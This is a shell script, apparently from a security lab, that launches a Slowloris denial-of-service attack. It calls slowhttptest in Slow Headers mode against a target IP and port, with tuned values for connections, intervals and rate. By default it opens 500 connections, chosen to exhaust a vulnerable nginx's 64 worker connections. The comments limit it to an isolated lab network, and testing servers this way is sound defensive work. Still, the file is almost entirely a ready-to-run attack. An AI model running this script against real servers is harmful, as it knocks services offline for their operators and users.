#!/bin/sh
# Mantém cabeçalhos incompletos para medir o impacto de conexões HTTP lentas.
# attack_slowloris.sh - Ataque Slowloris (slowhttptest, modo Slow Headers)
# contra o alvo do laboratorio.
#
# Uso:
#   attack_slowloris.sh <alvo_ip> <duracao_segundos> [conexoes]
#
# conexoes (opcional, padrao 500): numero de conexoes simultaneas abertas,
# pensado para exceder o worker_connections do nginx vulneravel (64).
#
# Exclusivo para o ambiente isolado de laboratorio (rede 172.25.0.0/24).
set -eu

ALVO_IP="${1:?Uso: attack_slowloris.sh <alvo_ip> <duracao_segundos> [conexoes]}"
DURACAO="${2:?Uso: attack_slowloris.sh <alvo_ip> <duracao_segundos> [conexoes]}"
CONEXOES="${3:-500}"
PORTA="${PORTA_ALVO:-80}"

case "$DURACAO" in
    ''|*[!0-9]*) echo "Erro: duracao_segundos deve ser um inteiro positivo" >&2; exit 2 ;;
esac
case "$CONEXOES" in
    ''|*[!0-9]*) echo "Erro: conexoes deve ser um inteiro positivo" >&2; exit 2 ;;
esac

echo "[attack_slowloris] alvo=${ALVO_IP}:${PORTA} duracao=${DURACAO}s conexoes=${CONEXOES}"

# -H        : modo Slow Headers (envia cabecalhos HTTP incompletos aos poucos)
# -c        : numero de conexoes simultaneas a abrir
# -i        : intervalo (s) entre o envio de dados parciais em cada conexao
# -r        : taxa (conexoes/s) de abertura de novas conexoes
# -l        : duracao total do teste em segundos
# -x        : tamanho maximo de cada fragmento de dado enviado
# -p        : timeout (s) de espera por uma resposta do servidor
# -u        : URL alvo
set +e
slowhttptest -H \
    -c "${CONEXOES}" \
    -i 10 \
    -r 200 \
    -l "${DURACAO}" \
    -x 24 \
    -p 3 \
    -u "http://${ALVO_IP}:${PORTA}/"
STATUS=$?
set -e

echo "[attack_slowloris] finalizado (status=${STATUS})"
